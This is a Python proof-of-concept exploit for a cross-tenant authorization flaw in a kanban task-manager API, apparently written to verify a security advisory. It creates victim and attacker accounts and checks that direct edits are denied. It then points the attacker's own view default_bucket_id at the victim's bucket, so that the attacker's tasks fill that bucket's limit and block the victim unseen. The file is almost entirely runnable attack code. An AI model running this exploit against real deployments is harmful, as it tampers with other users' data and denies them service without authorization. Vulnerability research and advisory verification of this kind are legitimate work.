#!/usr/bin/env python3
# Cross-tenant bucket reference via ProjectView.Update default_bucket_id (sibling of GHSA-569v-q83c-3j3g)
import json, sys, time, urllib.request, urllib.error, secrets

BASE = (sys.argv[1] if len(sys.argv) > 1 else "http://127.0.0.1:3456").rstrip("/") + "/api/v1"

def req(m, p, body=None, tok=None):
    for _ in range(20):
        st, r = _req(m, p, body, tok)
        if st != 429:
            return st, r
        time.sleep(7)  # unauthenticated routes are rate limited (10/min)
    return st, r

def _req(m, p, body=None, tok=None):
    d = json.dumps(body).encode() if body is not None else None
    h = {"Content-Type": "application/json"}
    if tok:
        h["Authorization"] = "Bearer " + tok
    r = urllib.request.Request(BASE + p, data=d, method=m, headers=h)
    try:
        with urllib.request.urlopen(r, timeout=30) as x:
            raw = x.read()
            return x.status, (json.loads(raw) if raw else None)
    except urllib.error.HTTPError as e:
        return e.code, e.read().decode(errors="replace")[:300]

def fail(msg):
    print("FAIL:", msg)
    print("PROOF: FAILED")
    sys.exit(1)

def user(prefix):
    n = prefix + secrets.token_hex(4)
    st, _ = req("POST", "/register", {"username": n, "email": n + "@example.com", "password": "Passw0rd!123"})
    if st != 200:
        fail("register " + n)
    st, r = req("POST", "/login", {"username": n, "password": "Passw0rd!123"})
    if st != 200:
        fail("login " + n)
    return r["token"]

def kanban(pid, tok):
    st, views = req("GET", f"/projects/{pid}/views", tok=tok)
    if st != 200:
        fail("list views")
    return [x for x in views if x["view_kind"] == "kanban"][0]

try:
    victim = user("victim")
    attacker = user("attacker")
    st, vp = req("PUT", "/projects", {"title": "victim project"}, victim)
    st2, ap = req("PUT", "/projects", {"title": "attacker project"}, attacker)
    if st != 201 or st2 != 201:
        fail("create projects")
    vk = kanban(vp["id"], victim)
    ak = kanban(ap["id"], attacker)
    vb = vk["default_bucket_id"]
    print(f"victim project {vp['id']} kanban view {vk['id']} bucket {vb}; attacker project {ap['id']} kanban view {ak['id']}")

    # Victim gives their bucket a WIP limit of 2 and puts one task in it.
    st, _ = req("POST", f"/projects/{vp['id']}/views/{vk['id']}/buckets/{vb}", {"title": "To-Do", "limit": 2}, victim)
    if st != 200:
        fail("victim set limit")
    st, _ = req("PUT", f"/projects/{vp['id']}/tasks", {"title": "victim task 1", "bucket_id": vb}, victim)
    if st != 201:
        fail("victim task 1")

    # CONTROL 1: attacker cannot modify the victim's bucket or view directly.
    st, _ = req("POST", f"/projects/{vp['id']}/views/{vk['id']}/buckets/{vb}", {"title": "pwn", "limit": 1}, attacker)
    print("control: attacker updates victim bucket ->", st)
    if st not in (403, 404):
        fail("control 1 did not deny")
    st, _ = req("POST", f"/projects/{vp['id']}/views/{vk['id']}", dict(vk, title="pwn"), attacker)
    print("control: attacker updates victim view ->", st)
    if st not in (403, 404):
        fail("control 1b did not deny")

    # CONTROL 2: attacker's normal activity in their own project does not touch the victim's bucket.
    st, _ = req("PUT", f"/projects/{ap['id']}/tasks", {"title": "attacker normal task"}, attacker)
    if st != 201:
        fail("attacker normal task")
    st, _ = req("GET", f"/projects/{vp['id']}/views/{vk['id']}/buckets", tok=victim)
    if st != 200:
        fail("victim list buckets")

    # GAP: attacker points THEIR OWN kanban view's default_bucket_id at the victim's bucket.
    body = dict(ak)
    body["default_bucket_id"] = vb
    st, r = req("POST", f"/projects/{ap['id']}/views/{ak['id']}", body, attacker)
    print("attacker sets own view default_bucket_id ->", st, (r.get("default_bucket_id") if isinstance(r, dict) else r))
    if st != 200 or r.get("default_bucket_id") != vb:
        fail("view update rejected (fix holds)")

    # Any task the attacker now creates in their own project is filed into the victim's bucket.
    st, _ = req("PUT", f"/projects/{ap['id']}/tasks", {"title": "attacker task in victim bucket"}, attacker)
    if st != 201:
        fail("attacker task")

    # Victim can no longer add a 2nd task to their own bucket (limit 2, only 1 victim task in it).
    st, r = req("PUT", f"/projects/{vp['id']}/tasks", {"title": "victim task 2", "bucket_id": vb}, victim)
    print("victim adds 2nd task to own bucket (limit 2, holds 1 of theirs) ->", st, r if st != 201 else "")
    if st != 412:
        fail("victim was not blocked")

    # The phantom occupant is invisible to the victim in their kanban view.
    st, r = req("GET", f"/projects/{vp['id']}/views/{vk['id']}/tasks", tok=victim)
    titles = [t["title"] for b in (r or []) for t in (b.get("tasks") or [])] if st == 200 else []
    print("victim sees tasks in kanban:", titles)

    print("PROOF: OK")
    sys.exit(0)
except SystemExit:
    raise
except Exception as e:
    fail(repr(e))
